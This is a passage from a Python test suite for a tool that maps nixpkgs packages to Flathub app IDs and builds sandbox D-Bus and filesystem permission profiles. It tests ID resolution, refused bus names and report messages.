        res = self.r(program_names=["other"], homepage="https://Good.example.org", **good)
        self.assertEqual((res["appId"], res["method"]), ("org.example.Good", "desktop-id"))
        # another homepage, or none: not corroborated
        for home in ("https://evil.example.org/", "https://good.example.org/sub", None):
            res = self.r(program_names=["other"], pname="other", homepage=home, **good)
            self.assertEqual(res["method"], "synthesized", home)
        # a homepage alone, without the ID in the package, is a candidate only
        res = self.r(program_names=["other"], homepage="https://good.example.org/")
        self.assertEqual(
            (res["method"], res["heuristicCandidates"]), ("synthesized", ["org.example.Good"])
        )
        # program names that differ only in word separators
        self.db.perms["org.example.OrcaSlicer"] = {"command": "entrypoint"}
        self.db.perms["org.example.launcher"] = {"command": "ExampleGamesLauncher"}
        for name in ("orca-slicer", "orca_slicer", ".orca-slicer-wrapped", "Orca.Slicer"):
            self.assertTrue(self.db.corroborated("org.example.OrcaSlicer", [name]), name)
        self.assertTrue(self.db.corroborated("org.example.launcher", ["example-games-launcher"]))
        for name in ("orca", "slicer", "orca-slicer2", "orcas-licer-x"):
            self.assertFalse(self.db.corroborated("org.example.OrcaSlicer", [name]), name)

    def test_alias_keys(self):
        # the pname with the version's release line first, then the pname,
        # the desktop IDs and the programs
        self.assertEqual(
            A.alias_keys("tb", "153.9.0esr", ["tb.desktop"], ["tb", "tb"]),
            [
                ("byPname", "tb@esr"),
                ("byPname", "tb"),
                ("byDesktopId", "tb.desktop"),
                ("byBinary", "tb"),
            ],
        )
        for version, tag in (
            ("1.0-beta", "beta"),
            ("2.0_RC", "rc"),
            ("2.16.0", None),
            ("1.0rc1", None),
            ("unstable-2024-01-01", None),
            ("", None),
            (None, None),
            ("esr", None),
        ):
            self.assertEqual(A.release_line(version), tag, version)

    def test_plan_alias_keys_from_the_group_version(self):
        # the build looks up <pname>@<release line> with the version of the
        # group's owner: the package itself, or the dependency it came from
        seen = []

        def resolve(_db, **kw):
            seen.append(kw["alias_keys"][:2])
            return {"appId": "org.example.Good"}

        p = W.Plan.__new__(W.Plan)
        p.pkg = {"name": "tb-153.9.0esr", "pname": "tb", "version": "153.9.0esr"}
        p.spec = {}
        p.overrides = {}
        p.db = self.db
        dep = "/nix/store/" + "0" * 32 + "-dep-2.0esr"
        orig = W.appid_mod.resolve
        W.appid_mod.resolve = resolve
        try:
            for owners in ({W.SELF}, {dep}):
                g = W.Group("tb")
                g.owners = set(owners)
                p.resolve_group(g)
            # no version attribute: the one in the derivation name
            p.pkg = {"name": "tb-153.9.0esr", "pname": "tb", "version": None}
            g.owners = {W.SELF}
            p.resolve_group(g)
        finally:
            W.appid_mod.resolve = orig
        self.assertEqual(
            seen,
            [
                [("byPname", "tb@esr"), ("byPname", "tb")],
                [("byPname", "dep@esr"), ("byPname", "dep")],
                [("byPname", "tb@esr"), ("byPname", "tb")],
            ],
        )

    def test_provenance(self):
        p = self.db.provenance("org.example.Good")
        self.assertEqual(p["dbRef"], "app/org.example.Good/x86_64/stable")
        self.assertEqual(p["dbCommit"], "a" * 64)


class OwnIdVariants(unittest.TestCase):
    """A package matched to a Flathub app whose own ID differs from the
    Flathub ID only in case (Flathub's build rewrote the upstream ID): the
    program asks the bus for its own ID (GApplication), which the implicit
    --own=<appId>.* does not cover, as D-Bus names are case-sensitive.
    The builder grants own for that variant, derived from the package's own
    metainfo and desktop IDs."""

    def setUp(self):
        self.db = A.Database(
            os.path.join(FIXDB, "flathub-permissions.json"),
            os.path.join(FIXDB, "desktop-id-index.json"),
            os.path.join(FIXDB, "flathub-permissions.meta.json"),
            None,
        )
        self.db.aliases = {"byPname": {"pkg": "org.example.Good"}}

    def r(self, **kw):
        args = dict(
            override_id=None,
            metainfo_cands=[],
            desktop_ids=[],
            alias_keys=[("byPname", "pkg")],
            heuristic_names=[],
            homepage=None,
            pname="pkg",
        )
        args.update(kw)
        return A.resolve(self.db, **args)

    def test_case_variant_of_the_match(self):
        res = self.r(
            metainfo_cands=[("metainfo", "org.example.GOOD")],
            desktop_ids=["org.example.GOOD.desktop"],
        )
        self.assertEqual((res["appId"], res["method"]), ("org.example.Good", "alias"))
        self.assertEqual(res["ownIdVariants"], ["org.example.GOOD"])
        # an explicit appId override gets the same
        res = self.r(override_id="org.example.Good", desktop_ids=["org.example.GOOD.desktop"])
        self.assertEqual(res["ownIdVariants"], ["org.example.GOOD"])

    def test_only_case_variants(self):
        # another ID the package declares is not its Flathub identity
        res = self.r(metainfo_cands=[("metainfo", "org.other.Thing")])
        self.assertEqual(res["ownIdVariants"], [])
        # the same ID, an earlier ID (replaces) and no Flathub match: nothing
        self.assertEqual(self.r(desktop_ids=["org.example.Good.desktop"])["ownIdVariants"], [])
        self.assertEqual(
            self.r(metainfo_cands=[("replaces", "org.example.GOOD")])["ownIdVariants"], []
        )
        res = self.r(alias_keys=[], desktop_ids=["io.example.Unknown.desktop"])
        self.assertEqual((res["method"], res["ownIdVariants"]), ("own-id", []))
        res = self.r(alias_keys=[], pname="good")
        self.assertEqual((res["method"], res["ownIdVariants"]), ("synthesized", []))

    def test_refused_variants(self):
        # a variant that is a Flathub app's ID, or lies above one, would take
        # that app's bus names
        self.db.perms["org.example.GOOD"] = {}
        self.assertEqual(self.r(desktop_ids=["org.example.GOOD.desktop"])["ownIdVariants"], [])
        del self.db.perms["org.example.GOOD"]
        self.db.perms["org.example.GOOD.Plugin"] = {}
        self.assertEqual(self.r(desktop_ids=["org.example.GOOD.desktop"])["ownIdVariants"], [])
        # a variant at, below or above a desktop shell's bus name would
        # let the app own (and talk to) the shell's names
        for app_id, variant in (
            ("org.gnome.shell", "org.gnome.Shell"),
            ("org.gnome.shell.ext", "org.gnome.Shell.Ext"),
            ("org.kde.kwin", "org.kde.KWin"),
        ):
            res = self.r(override_id=app_id, desktop_ids=[variant + ".desktop"])
            self.assertEqual(res["ownIdVariants"], [], variant)
        # control: the same spelling change elsewhere is granted
        res = self.r(override_id="org.gnome.shellx", desktop_ids=["org.gnome.ShellX.desktop"])
        self.assertEqual(res["ownIdVariants"], ["org.gnome.ShellX"])

    def test_layer_grants_own(self):
        p, g = DisplayPolicyLayer.plan(DisplayPolicyLayer(), client="wayland")
        g.res["ownIdVariants"] = ["org.example.FAKE"]
        _s, layers, perms, _e, ctx = p.build_permissions(g)
        self.assertIn("nix-own-id:org.example.FAKE", layers)
        self.assertEqual(ctx.session_bus.get("org.example.FAKE.*"), "own")
        self.assertEqual(perms["sessionBus"].get("org.example.FAKE.*"), "own")
        # replacePermissions keeps it: it is part of the app's identity
        p, g = DisplayPolicyLayer.plan(
            DisplayPolicyLayer(), overrides={"fake": {"replacePermissions": True}}
        )
        g.res["ownIdVariants"] = ["org.example.FAKE"]
        _s, layers, _p, _e, ctx = p.build_permissions(g)
        self.assertEqual(ctx.session_bus.get("org.example.FAKE.*"), "own")

    def test_report_note(self):
        from flatnix_mkprofile.cli import GROUP_KEYS, _row_lines

        self.assertIn("ownIdVariants", GROUP_KEYS)
        g = {
            "appId": "org.example.Good",
            "method": "alias",
            "source": "flathub",
            "ownIdVariants": ["org.example.GOOD"],
        }
        row = {"package": "good-1", "decision": "wrapped", "reason": None, "groups": [g]}
        self.assertIn(
            "NOTE: may own its own ID org.example.GOOD (Flathub's ID differs only in case)",
            "\n".join(_row_lines(row)),
        )


class ChromiumTrayName(unittest.TestCase):
    """A Chromium 150-152 host (Electron 43 and 44) takes the well-known
    name org.freedesktop.StatusNotifierItem-<pid>-<n> for each tray icon.
    A profile that lets it talk to the tray watcher but not own that name
    gets a report CHECK with the exact grant (troubleshooting.md, "Electron
    tray icons"); Flatpak refuses the name the same way, so nothing is
    granted."""

    NAME = "org.freedesktop.StatusNotifierItem-2-1"
    SNW = {"org.kde.StatusNotifierWatcher": "talk"}

    def ctx(self, *args):
        return C.parse_finish_args(list(args))

    def test_check_only_where_the_name_is_refused(self):
        ctx = self.ctx("--talk-name=org.kde.StatusNotifierWatcher")
        self.assertEqual(W.tray_name_not_granted(True, ctx), self.NAME)
        # no such host, or no watcher: no tray at all, as the profile says
        self.assertIsNone(W.tray_name_not_granted(False, ctx))
        self.assertIsNone(W.tray_name_not_granted(True, self.ctx()))
        # granted exactly (the troubleshooting.md fix), by a wildcard over
        # it (not one over the portal names, which the launcher lowers), or
        # through an unfiltered bus
        for extra in (
            "--own-name=" + self.NAME,
            "--own-name=org.freedesktop.StatusNotifierItem-2-1.*",
            "--socket=session-bus",
        ):
            ctx = self.ctx("--talk-name=org.kde.StatusNotifierWatcher", extra)
            self.assertIsNone(W.tray_name_not_granted(True, ctx), extra)
        # a wildcard over the watcher counts as the watcher
        self.assertEqual(
            W.tray_name_not_granted(True, self.ctx("--talk-name=org.kde.*")), self.NAME
        )

    def test_report(self):
        from flatnix_mkprofile.cli import GROUP_KEYS, _row_lines

        self.assertIn("trayNameNotGranted", GROUP_KEYS)
        g = {
            "appId": "im.riot.Riot",
            "method": "alias",
            "source": "flathub",
            "trayNameNotGranted": self.NAME,
        }
        r = {
            "package": "element-desktop-1",
            "pname": "element-desktop",
            "decision": "wrapped",
            "reason": None,
            "groups": [g],
        }
        # the same under Flatpak: a NOTE
        self.assertIn(
            "NOTE: its Chromium asks for the tray name"
            " org.freedesktop.StatusNotifierItem-<pid>-<n>, which the profile does not"
            " grant, so its tray icon falls back to XEmbed, which Wayland desktops do"
            " not show (the same under Flatpak). Grant"
            " --own-name=org.freedesktop.StatusNotifierItem-2-1 with"
            " apps.element-desktop.permissions for it",
            "\n".join(_row_lines(r)),
        )
        g["passthrough"] = "launcher"
        self.assertNotIn("tray name", "\n".join(_row_lines(r)))


class RefusedOwnIdReport(unittest.TestCase):
    """An own ID that is refused (a reserved namespace, a desktop shell's
    name, above a Flathub ID) leaves the app with another ID. A GApplication
    or KDBusService program still registers the refused ID at start and
    exits when the proxy refuses it, so the manifest lists the ID with its
    reason and the report marks the group CHECK. Before, the refusal only
    reached the build log, once per candidate that named it."""

    def setUp(self):
        self.db = A.Database(
            os.path.join(FIXDB, "flathub-permissions.json"),
            os.path.join(FIXDB, "desktop-id-index.json"),
            os.path.join(FIXDB, "flathub-permissions.meta.json"),
            None,
        )

    def resolve(self, mi, desktop):
        return A.resolve(
            self.db,
            override_id=None,
            metainfo_cands=[("metainfo", m) for m in mi],
            desktop_ids=desktop,
            alias_keys=[],
            heuristic_names=[],
            homepage=None,
            pname="demo",
            program_names=["demo"],
        )

    def test_recorded_once(self):
        res = self.resolve(["org.gtk.ExampleDemo"], ["org.gtk.ExampleDemo.desktop"])
        self.assertEqual(res["appId"], "org.flatnix.demo")
        self.assertEqual(res["refusedOwnIds"], ["org.gtk.ExampleDemo"])

    def test_reasons(self):
        self.assertEqual(
            A.own_id_refusal(self.db, "org.gtk.ExampleDemo"), "reserved bus-name namespace org.gtk"
        )
        self.assertEqual(
            A.own_id_refusal(self.db, "org.gnome.Shell.Foo"),
            "covers or lies below the desktop shell's bus name org.gnome.Shell",
        )
        self.assertEqual(
            A.own_id_refusal(self.db, "org.example"), "above the Flathub app ID org.example.Good"
        )
        self.assertIsNone(A.own_id_refusal(self.db, "io.example.Fine"))

    def test_report(self):
        from flatnix_mkprofile.cli import GROUP_KEYS, _row_lines

        self.assertIn("refusedOwnIds", GROUP_KEYS)
        g = {
            "appId": "org.flatnix.demo",
            "method": "synthesized",
            "source": "strict",
            "refusedOwnIds": [
                {"id": "org.gtk.ExampleDemo", "reason": "reserved bus-name namespace org.gtk"}
            ],
        }
        r = {"package": "demo-1", "pname": "demo", "decision": "wrapped", "reason": None}
        r["groups"] = [g]
        self.assertIn(
            "CHECK: own ID org.gtk.ExampleDemo refused (reserved bus-name namespace org.gtk)."
            " The app runs as org.flatnix.demo, and an app that registers"
            " org.gtk.ExampleDemo on D-Bus (GApplication, KDBusService) cannot start."
            " Set apps.demo.appId to an ID the app uses that is not refused, or exclude it",
            "\n".join(_row_lines(r)),
        )


class OtherDeclaredIds(unittest.TestCase):
    """A package matched to a Flathub app (or given an appId) whose own ID
    differs from that app ID in more than case: the implicit
    --own=<appId>.* does not cover it, and a GApplication or KDBusService
    program that registers it exits at start. flatnix grants nothing (a
    package can declare any ID, architecture.md 5.2); the report says
    CHECK with the exact grant, for IDs a user could grant."""

    def setUp(self):
        self.db = A.Database(
            os.path.join(FIXDB, "flathub-permissions.json"),
            os.path.join(FIXDB, "desktop-id-index.json"),
            os.path.join(FIXDB, "flathub-permissions.meta.json"),
            None,
        )
        self.db.aliases = {"byPname": {"pkg": "org.example.Good"}}

    def r(self, **kw):
        args = dict(
            override_id=None,
            metainfo_cands=[],
            desktop_ids=[],
            alias_keys=[("byPname", "pkg")],
            heuristic_names=[],
            homepage=None,
            pname="pkg",
        )
        args.update(kw)
        return A.resolve(self.db, **args)

    def test_listed(self):
        res = self.r(metainfo_cands=[("metainfo", "io.upstream.Pkg")])
        self.assertEqual((res["appId"], res["method"]), ("org.example.Good", "alias"))
        self.assertEqual(res["otherDeclaredIds"], ["io.upstream.Pkg"])
        # the primary desktop ID too, once
        res = self.r(
            metainfo_cands=[("metainfo", "io.upstream.Pkg")],
            desktop_ids=["io.upstream.Pkg.desktop", "io.upstream.PkgSettings.desktop"],
        )
        self.assertEqual(res["otherDeclaredIds"], ["io.upstream.Pkg"])

    def test_not_listed(self):
        for kw in (
            # the app ID, a name below it, a case variant (ownIdVariants)
            {"metainfo_cands": [("metainfo", "org.example.Good")]},
            {"desktop_ids": ["org.example.Good.Settings.desktop"]},
            {"metainfo_cands": [("metainfo", "org.example.GOOD")]},
            # provides and replaces name other or earlier IDs
            {"metainfo_cands": [("provides", "io.upstream.Pkg")]},
            {"metainfo_cands": [("replaces", "io.upstream.Pkg")]},
            # never grantable: invalid, reserved, a desktop shell's name
            {"desktop_ids": ["pkg.desktop"]},
            {"metainfo_cands": [("metainfo", "org.gtk.Pkg")]},
            {"metainfo_cands": [("metainfo", "org.gnome.Shell.Pkg")]},
        ):
            self.assertEqual(self.r(**kw)["otherDeclaredIds"], [], kw)
        # another Flathub app's ID
        self.db.perms["io.other.App"] = {}
        res = self.r(metainfo_cands=[("metainfo", "io.other.App")])
        self.assertEqual(res["otherDeclaredIds"], [])
        # an ID the package chose itself, or a synthesized one: resolution
        # already took it, or refusedOwnIds says why not
        res = self.r(alias_keys=[], metainfo_cands=[("metainfo", "io.upstream.Pkg")])
        self.assertEqual((res["method"], res["otherDeclaredIds"]), ("own-id", []))

    def test_not_owned(self):
        ctx = C.parse_finish_args([])
        self.assertEqual(W.declared_ids_not_owned(["io.upstream.Pkg"], ctx), ["io.upstream.Pkg"])
        # the documented grant, a wildcard over it, an unfiltered bus
        for grant in (
            "--own-name=io.upstream.Pkg",
            "--own-name=io.upstream.*",
            "--socket=session-bus",
        ):
            ctx = C.parse_finish_args([grant])
            self.assertEqual(W.declared_ids_not_owned(["io.upstream.Pkg"], ctx), [], grant)
        # talk is not enough to register a name
        ctx = C.parse_finish_args(["--talk-name=io.upstream.Pkg"])
        self.assertEqual(W.declared_ids_not_owned(["io.upstream.Pkg"], ctx), ["io.upstream.Pkg"])

    def test_report(self):
        from flatnix_mkprofile.cli import GROUP_KEYS, _row_lines

        self.assertIn("declaredIdsNotOwned", GROUP_KEYS)
        g = {
            "appId": "org.example.Good",
            "method": "alias",
            "source": "flathub",
            "declaredIdsNotOwned": ["io.upstream.Pkg"],
        }
        r = {"package": "pkg-1", "pname": "pkg", "decision": "wrapped", "reason": None}
        r["groups"] = [g]
        self.assertIn(
            "CHECK: the package declares the app ID io.upstream.Pkg but runs as"
            " org.example.Good: an app that registers io.upstream.Pkg on D-Bus"
            " (GApplication, KDBusService) cannot start. Grant"
            " --own-name=io.upstream.Pkg with apps.pkg.permissions if it does",
            "\n".join(_row_lines(r)),
        )


class DependencyServices(unittest.TestCase):
    """A package that links a library whose package ships a session D-Bus
    service (nixpkgs evolution and evolution-data-server) talks to the
    host's service, which Flathub's build bundles under the app ID instead.
    The profile hides that name, so the report says CHECK with the grant
    that would reach the host's service; nothing is granted."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.store = os.path.realpath(self._tmp.name)
        self.pkg = self.store + "/aaaa-app-1.0"
        self.dep = self.store + "/bbbb-data-server-2.0"
        self.indirect = self.store + "/cccc-indirect-1.0"
        for root, names in (
            (self.pkg, ["org.example.App.service"]),
            (
                self.dep,
                [
                    "org.example.data.Sources5",
                    "org.example.data.Calendar8",
                    "org.freedesktop.portal.Tracker",
                    "org.example.App.Helper",
                    "org.example.Granted",
                    "org.example.Wild.One",
                ],
            ),
            (self.indirect, ["org.example.Indirect"]),
        ):
            d = os.path.join(root, "share/dbus-1/services")
            os.makedirs(d)
            for n in names:
                n = n.removesuffix(".service")
                with open(os.path.join(d, n + ".service"), "w") as f:
                    f.write(f"[D-BUS Service]\nName={n}\nExec=/bin/false\n")
        with open(os.path.join(self.dep, "share/dbus-1/services/broken.service"), "w") as f:
            f.write("[D-BUS Service]\nName=not a name\n")

    def tearDown(self):
        self._tmp.cleanup()

    def plan(self, grants=()):
        p = W.Plan.__new__(W.Plan)
        p.oti = ["out"]
        p.orig = p.given = {"out": self.pkg}
        p.graph = {self.pkg: [self.pkg, self.dep], self.dep: [self.indirect], self.indirect: []}
        g = W.Group(W.SELF)
        g.owners = {W.SELF}
        g.app_id = "org.example.App"
        g.ctx = C.parse_finish_args(list(grants))
        p.groups = [g]
        return p, g

    def test_direct_references_only(self):
        p, g = self.plan(["--talk-name=org.example.Granted", "--own-name=org.example.Wild.*"])
        self.assertEqual(
            p.dependency_services(g),
            [
                {"name": "org.example.data.Calendar8", "package": "data-server-2.0"},
                {"name": "org.example.data.Sources5", "package": "data-server-2.0"},
            ],
        )
        # `see` does not reach a service
        p, g = self.plan(["--talk-name=org.example.data.*"])
        g.ctx.session_bus["org.example.Granted"] = "see"
        self.assertEqual(
            [s["name"] for s in p.dependency_services(g)],
            ["org.example.Granted", "org.example.Wild.One"],
        )
        # in an aggregate, another group's package is an app, not a library
        other = W.Group(self.dep)
        other.owners = {self.dep}
        p.groups.append(other)
        self.assertEqual([s["name"] for s in p.dependency_services(g)], [])
        p.groups.remove(other)
        # no permissions built (a group the build did not wrap): nothing
        g.ctx = None
        self.assertEqual(p.dependency_services(g), [])
        # no graph (classify without one): nothing
        p, g = self.plan()
        p.graph = {}
        self.assertEqual(p.dependency_services(g), [])

    def test_report_check(self):
        from flatnix_mkprofile.cli import GROUP_KEYS, _row_lines

        self.assertIn("dependencyServices", GROUP_KEYS)
        g = {
            "appId": "org.example.App",
            "method": "desktop-id",
            "source": "flathub",
            "pname": "app",
            "dependencyServices": [
                {"name": "org.example.data.Calendar8", "package": "data-server-2.0"},
                {"name": "org.example.data.Sources5", "package": "data-server-2.0"},
            ],
        }
        row = {"package": "app-1.0", "decision": "wrapped", "reason": None, "groups": [g]}
        text = "\n".join(_row_lines(row))
        self.assertIn(
            "CHECK: links data-server-2.0, whose session D-Bus services its profile hides:"
            " org.example.data.Calendar8 org.example.data.Sources5.",
            text,
        )
        self.assertIn(
            'apps.app.permissions = [ "--talk-name=org.example.data.Calendar8"'
            ' "--talk-name=org.example.data.Sources5" ]',
            text,
        )
        # the line must parse: a package name that is a Nix keyword or has
        # other characters is quoted, an app ID too
        for pname, attr in (("with", '"with"'), ("gtk+3", '"gtk+3"'), ("a.b", '"org.example.App"')):
            g["pname"] = pname
            self.assertIn(f"apps.{attr}.permissions = [", "\n".join(_row_lines(row)), pname)
        g["passthrough"] = "x"
        self.assertNotIn("D-Bus services its profile hides", "\n".join(_row_lines(row)))

    def test_unknown_app_check_key_quoted(self):
        from flatnix_mkprofile.cli import _row_lines

        g = {"appId": "org.flatnix.with", "method": "synthesized", "source": "strict"}
        row = {"package": "with-1.0", "decision": "wrapped", "reason": None, "groups": [g]}
        for pname, attr in (("with", '"with"'), ("gtk+3", '"gtk+3"'), ("fake", "fake")):
            g["pname"] = pname
            self.assertIn(
                f"grant permissions with apps.{attr}.permissions or", "\n".join(_row_lines(row))
            )

    def test_fhs_launcher_error_key_quoted(self):
        # FHS mode: the `apps.<pname>.enable = false` line must parse
        from flatnix_mkprofile.wrap import Plan

        with tempfile.TemporaryDirectory() as d:
            with open(os.path.join(d, "launchers.json"), "w", encoding="utf-8") as f:
                json.dump(
                    {"errors": [{"entries": ["x"], "path": "/x", "reason": "r"}], "launchers": []},
                    f,
                )
            for pname, attr in (("with", '"with"'), ("gtk+3", '"gtk+3"'), ("fake", "fake")):
                p = Plan.__new__(Plan)
                p.pkg = {"name": f"{pname}-1.0", "pname": pname}
                p.fhs = FM.FhsMode({"launchers": d, "rootfs": "/nix/store/x-rootfs"}, p.pkg)
                with self.assertRaises(W.BuildError) as e:
                    p.fhs.find_fhs_launchers()
                self.assertIn(f"apps.{attr}.enable = false", str(e.exception))


class EolRebaseIdentity(unittest.TestCase):
    """docs/updates.md 3: Flathub's `eolRebase` marks both renames and
    end-of-life apps superseded by another program. The package's own IDs
    decide: a package that still ships the old ID keeps it (its code owns
    bus names under that ID); the new ID is taken, and the old data moved,
    only for a package that ships the new ID and itself declares the old
    one. Real database entries."""

    def setUp(self):
        idx = os.path.join(os.path.dirname(FULLDB), "desktop-id-index.json")
        if not (os.path.exists(FULLDB) and os.path.exists(idx)):
            self.skipTest(f"no database at {FULLDB}")
        self.db = A.Database(FULLDB, idx, None, None)

    def r(self, ids, programs, extra=()):
        return A.resolve(
            self.db,
            override_id=None,
            metainfo_cands=[("metainfo", ids[0]), ("launchable", ids[0] + ".desktop")]
            + list(extra),
            desktop_ids=[i + ".desktop" for i in ids],
            alias_keys=[],
            heuristic_names=[],
            homepage=None,
            pname=programs[0],
            program_names=programs,
        )

    def assertKept(self, res, old, new):
        self.assertEqual(
            (res["appId"], res["matched"], res["eolRebasedFrom"], res["eolRebaseNotFollowed"]),
            (old, True, None, new),
        )

    def test_superseded_by_another_program(self):
        # cheese is not GNOME Snapshot; input-leap is not Deskflow
        self.assertKept(
            self.r(["org.gnome.Cheese"], ["cheese"]), "org.gnome.Cheese", "org.gnome.Snapshot"
        )
        self.assertKept(
            self.r(["io.github.input_leap.input-leap"], ["input-leap"]),
            "io.github.input_leap.input-leap",
            "org.deskflow.deskflow",
        )

    def test_renamed_but_package_uses_old_id(self):
        # minder 2.0.9 and tuner still use the old ID as GApplication ID
        self.assertKept(
            self.r(["com.github.phase1geo.minder"], ["com.github.phase1geo.minder"]),
            "com.github.phase1geo.minder",
            "io.github.phase1geo.minder",
        )
        self.assertKept(
            self.r(["com.github.louis77.tuner"], ["com.github.louis77.tuner"]),
            "com.github.louis77.tuner",
            "io.github.tuner_labs.tuner",
        )

    def test_rename_declared_by_package(self):
        # a later build with the new ID that declares the old one: the data
        # in ~/.var/app/<old> moves (launcher run/appdata.rs)
        res = self.r(
            ["io.github.phase1geo.minder"],
            ["io.github.phase1geo.minder"],
            extra=[("replaces", "com.github.phase1geo.minder")],
        )
        self.assertEqual(
            (res["appId"], res["eolRebasedFrom"], res.get("eolRebaseNotFollowed")),
            ("io.github.phase1geo.minder", "com.github.phase1geo.minder", None),
        )
        # `replaces` is never an identity of its own
        res = self.r(["org.example.Unknown"], ["x"], extra=[("replaces", "org.gnome.Cheese")])
        self.assertEqual((res["appId"], res["method"]), ("org.example.Unknown", "own-id"))

    def test_new_id_without_declaration_moves_nothing(self):
        # Snapshot does not declare Cheese: Cheese's data is not Snapshot's
        res = self.r(["org.gnome.Snapshot"], ["snapshot"])
        self.assertEqual((res["appId"], res["eolRebasedFrom"]), ("org.gnome.Snapshot", None))

    def test_parse_metainfo_replaces(self):
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "m.xml")
            with open(p, "w") as f:
                f.write(
                    '<component type="desktop-application"><id>org.example.New</id>'
                    "<replaces><id>org.example.Old</id></replaces></component>"
                )
            cands, _ = A.parse_metainfo(p)
        self.assertEqual(cands, [("metainfo", "org.example.New"), ("replaces", "org.example.Old")])


class CuratedNixOverrides(unittest.TestCase):
    """lib/data/nix-overrides.json against the real database: every key is
    an app of the database, every entry parses, and every revocation
    (--nofilesystem, --no-talk-name, --system-no-talk-name) still revokes a
    grant the database entry makes, so that a stale entry shows up when the
    weekly refresh drops the grant."""

    REVOKE = {
        "nofilesystem": "filesystems",
        "no-talk-name": "session_bus",
        "system-no-talk-name": "system_bus",
    }

    def setUp(self):
        if not (os.path.exists(FULLDB) and os.path.exists(NIX_OVERRIDES)):
            self.skipTest(f"no database at {FULLDB} or no {NIX_OVERRIDES}")
        with open(FULLDB) as f:
            self.db = json.load(f)
        with open(NIX_OVERRIDES) as f:
            self.overrides = {k: v for k, v in json.load(f).items() if not k.startswith("_")}

    def effective(self, app):
        """The Flathub layer and the nix-overrides layer of `app`, per
        architecture, as wrap.py merges them."""
        out = {}
        for arch in self.db[app].get("arches") or ["x86_64"]:
            base = C.flathub_base_context(C.entry_for_arch(self.db[app], arch), [])
            merged = C.flathub_base_context(C.entry_for_arch(self.db[app], arch), [])
            merged.merge(C.parse_finish_args(self.overrides.get(app, [])))
            out[arch] = (base, merged)
        return out

    def test_entries_parse_and_name_database_apps(self):
        for app, args in self.overrides.items():
            with self.subTest(app=app):
                self.assertIn(app, self.db)
                self.assertIsInstance(args, list)
                C.parse_finish_args(args)

    def test_revocations_are_not_stale(self):
        for app, args in self.overrides.items():
            for arg in args:
                opt, _, value = arg.lstrip("-").partition("=")
                if opt not in self.REVOKE:
                    continue
                with self.subTest(app=app, arg=arg):
                    if opt == "nofilesystem":
                        value, _m = C.parse_filesystem(value, True)
                    granted = False
                    for base, _merged in self.effective(app).values():
                        table = getattr(base, self.REVOKE[opt])
                        if opt == "nofilesystem":
                            granted |= table.get(value, C.MODE_NONE) != C.MODE_NONE
                        else:
                            granted |= table.get(value, "none") != "none"
                    self.assertTrue(granted, f"{app}: {arg} revokes nothing the database grants")

    def test_withheld_database_widenings(self):
        # Grants a database refresh added to an aliased app that flatnix
        # withholds for its nixpkgs build (lib/README.md, "nix-overrides").
        withheld = {
            "io.github.CyberTimon.RapidRAW": {
                "filesystems": ["/var/lib/colord/icc", "xdg-data/icc"],
                "system_bus": ["org.freedesktop.ColorManager"],
            },
        }
        for app, grants in withheld.items():
            if app not in self.db:
                continue
            for arch, (_base, ctx) in self.effective(app).items():
                with self.subTest(app=app, arch=arch):
                    for fs in grants.get("filesystems", []):
                        self.assertEqual(ctx.filesystems.get(fs, C.MODE_NONE), C.MODE_NONE, fs)
                    for name in grants.get("system_bus", []):
                        self.assertIn(ctx.system_bus.get(name, "none"), ("none", None), name)


class RealPackageIdentity(unittest.TestCase):
    """Packages whose Flathub identity the curated data or the package's
    own files must give, with the real database and lib/data/aliases.json.
    The inputs are what the nixpkgs packages ship (desktop and metainfo
    IDs, programs, meta.homepage, version)."""

    def setUp(self):
        idx = os.path.join(os.path.dirname(FULLDB), "desktop-id-index.json")
        if not (os.path.exists(FULLDB) and os.path.exists(idx)):
            self.skipTest(f"no database at {FULLDB}")
        self.db = A.Database(FULLDB, idx, None, ALIASES)

    def r(self, pname, version, programs, desktop_ids=(), metainfo=(), homepage=None):
        return A.resolve(
            self.db,
            override_id=None,
            metainfo_cands=[("metainfo", m) for m in metainfo],
            desktop_ids=list(desktop_ids),
            alias_keys=A.alias_keys(pname, version, desktop_ids, programs),
            heuristic_names=[],
            homepage=homepage,
            pname=pname,
            program_names=list(programs),
        )

    def assertApp(self, res, app_id):
        self.assertEqual((res["appId"], res["matched"]), (app_id, True), res)

    def test_own_flathub_id_with_the_same_homepage(self):
        # ships the Flathub IDs; its program is named differently
        res = self.r(
            "protonup-qt",
            "2.16.0",
            ["protonup-qt", ".protonup-qt-wrapped"],
            desktop_ids=["net.davidotek.pupgui2.desktop"],
            metainfo=["net.davidotek.pupgui2"],
            homepage="https://davidotek.github.io/protonup-qt/",
        )
        self.assertApp(res, "net.davidotek.pupgui2")

    def test_own_flathub_id_program_spelled_with_separators(self):
        # orca-slicer is the last ID component OrcaSlicer, with a hyphen
        res = self.r(
            "orca-slicer",
            "2.5.3",
            ["orca-slicer", ".orca-slicer-wrapped"],
            desktop_ids=["com.orcaslicer.OrcaSlicer.desktop"],
            homepage="https://github.com/OrcaSlicer/OrcaSlicer",
        )
        self.assertApp(res, "com.orcaslicer.OrcaSlicer")

    def test_curated_alias(self):
        res = self.r(
            "epic-games-launcher",
            "0.129.0",
            ["epic-games-launcher"],
            desktop_ids=["epic-games-launcher.desktop"],
            homepage="https://launcher.epicgames.com/",
        )
        self.assertApp(res, "com.epicgames.launcher")

    def test_curated_alias_with_a_second_signal(self):
        # Popular apps that the app matrix found without their Flathub
        # permissions. An alias for the pname alone is not adopted: the
        # desktop file, the program or the homepage has to name the app too.
        for pname, version, programs, desktop, homepage, app_id in (
            (
                "jan",
                "0.8.8",
                ["Jan-Desktop"],
                "Jan.desktop",
                "https://github.com/janhq/jan",
                "ai.jan.Jan",
            ),
            (
                "protonmail-desktop",
                "1.16.1",
                ["proton-mail"],
                "proton-mail.desktop",
                "https://github.com/ProtonMail/WebClients",
                "me.proton.Mail",
            ),
            (
                "arduino-ide",
                "2.3.10",
                ["arduino-ide"],
                "arduino-ide.desktop",
                "https://www.arduino.cc/en/software",
                "cc.arduino.IDE2",
            ),
            (
                "threema-desktop",
                "1.2.50",
                ["threema"],
                "threema-desktop.desktop",
                "https://threema.ch",
                "ch.threema.threema-desktop",
            ),
            (
                "masterpdfeditor",
                "5.9.99",
                ["masterpdfeditor5"],
                "net.code-industry.masterpdfeditor5.desktop",
                "https://code-industry.net/free-pdf-editor/",
                "net.code_industry.MasterPDFEditor",
            ),
        ):
            with self.subTest(pname):
                res = self.r(pname, version, programs, desktop_ids=[desktop], homepage=homepage)
                self.assertApp(res, app_id)

    def test_release_line_in_the_version(self):
